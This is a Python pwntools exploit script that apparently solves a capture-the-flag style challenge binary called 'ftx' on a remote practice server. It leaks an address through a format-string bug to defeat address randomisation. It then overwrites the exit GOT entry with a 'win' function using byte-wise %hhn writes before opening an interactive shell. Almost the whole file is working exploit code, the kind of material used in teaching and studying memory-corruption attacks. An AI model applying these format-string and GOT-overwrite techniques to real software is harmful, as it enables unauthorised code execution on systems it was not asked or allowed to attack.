from pwn import *

host = "6447.lol"
port = "4002"
local = "./ftx"

import math

def is_perfect_square(n):
    sqrt = int(math.sqrt(n))
    return sqrt * sqrt == n

def is_fibonacci(n):
    return is_perfect_square(5 * n * n + 4) or is_perfect_square(5 * n * n - 4)

# context.log_level = "error"
# for i in range(140):
# 	p = process("./ftx")
# 	p.sendline(f'AAAABBBB%{i}$p'.encode())
# 	p.sendline(b'g')
# 	p.sendline(b'1')
# 	p.recvuntil(b'out:\n')
# 	ext_list = p.recvuntil(b'$ ').replace(b'$ ', b'').split(b'\n')[0:5]
# 	numbers = [int(item.decode().split(') ')[1]) for item in ext_list]
# 	bad_choice = 0
# 	for index, num in enumerate(numbers):
# 			if not is_fibonacci(num):
# 					bad_choice = index + 1
# 					break
# 	p.sendline(f'{bad_choice}'.encode())
# 	print(f'{i} ' +p.recvuntil(b'!').decode().strip().split(' ')[-1].replace('!', ''))
# 	p.close()

p = remote(host, port)
# p = process(local)
win = 0x1219
exit_got = 0x4290
run_game_var_offset = 0x226d

# print(hex(win))
# print(hex(exit_got))

p.sendline(f'%81$p'.encode())
p.sendline(b'g')
p.sendline(b'1')
p.recvuntil(b'out:\n')
ext_list = p.recvuntil(b'$ ').replace(b'$ ', b'').split(b'\n')[0:5]
numbers = [int(item.decode().split(') ')[1]) for item in ext_list]
bad_choice = 0
for index, num in enumerate(numbers):
		if not is_fibonacci(num):
				bad_choice = index + 1
				break
p.sendline(f'{bad_choice}'.encode())
leak = p.recvuntil(b'!').decode().strip().split(' ')[-1].replace('!', '')
# print(f'{8} ' + leak)

leak_hex = int(leak, 16)
base_address = leak_hex - run_game_var_offset

# print(base_address)
print('base_address = ' + hex(base_address))
p.sendline(b'y')

# fmt string
p.sendline(b'c')
stack_ptr = 8 + 12
exit_got_addr = base_address + exit_got 
win_address = p64(base_address + win)


fmt = f"%{win_address[0]}c%{stack_ptr}$hhn"
fmt += f"%{(win_address[1] - win_address[0]) & 0xff}c%{stack_ptr + 1}$hhn"
fmt += f"%{(win_address[2] - win_address[1]) & 0xff}c%{stack_ptr + 2}$hhn"
fmt += f"%{(win_address[3] - win_address[2]) & 0xff}c%{stack_ptr + 3}$hhn"
fmt += f"%{(win_address[4] - win_address[3]) & 0xff}c%{stack_ptr + 4}$hhn"
fmt += f"%{(win_address[5] - win_address[4]) & 0xff}c%{stack_ptr + 5}$hhn"
# fmt += f"%{(win_address[6] - win_address[5]) & 0xff}c%{stack_ptr + 6}$hhn"
# fmt += f"%{(win_address[7] - win_address[6]) & 0xff}c%{stack_ptr + 7}$hhn"
print('win_address = ' + hex(base_address + win))
print('exit_address = ' + hex(exit_got_addr))
print(hex((win_address[1] - win_address[0])))
print('fmt_string_payload = ' + fmt)
print(len(fmt))

fmt_length = len(fmt)
padded_size = 12 * 8
payload = fmt.ljust(padded_size, '\x01').encode()

fmt_dest = b""
for i in range(8):
    fmt_dest += p64(exit_got_addr + i)
# print(fmt_dest)
payload += fmt_dest

# print(len(payload))
# print(payload)
# pause()
p.sendline(payload)

p.sendline(b'g')
p.sendline(b'1')
p.recvuntil(b'out:\n')
ext_list = p.recvuntil(b'$ ').replace(b'$ ', b'').split(b'\n')[0:5]
numbers = [int(item.decode().split(') ')[1]) for item in ext_list]
bad_choice = 0
for index, num in enumerate(numbers):
		if not is_fibonacci(num):
				bad_choice = index + 1
				break

p.sendline(f'{bad_choice}'.encode())
p.sendline(b'y')
p.sendline(b'q')

p.interactive()
# p.close()
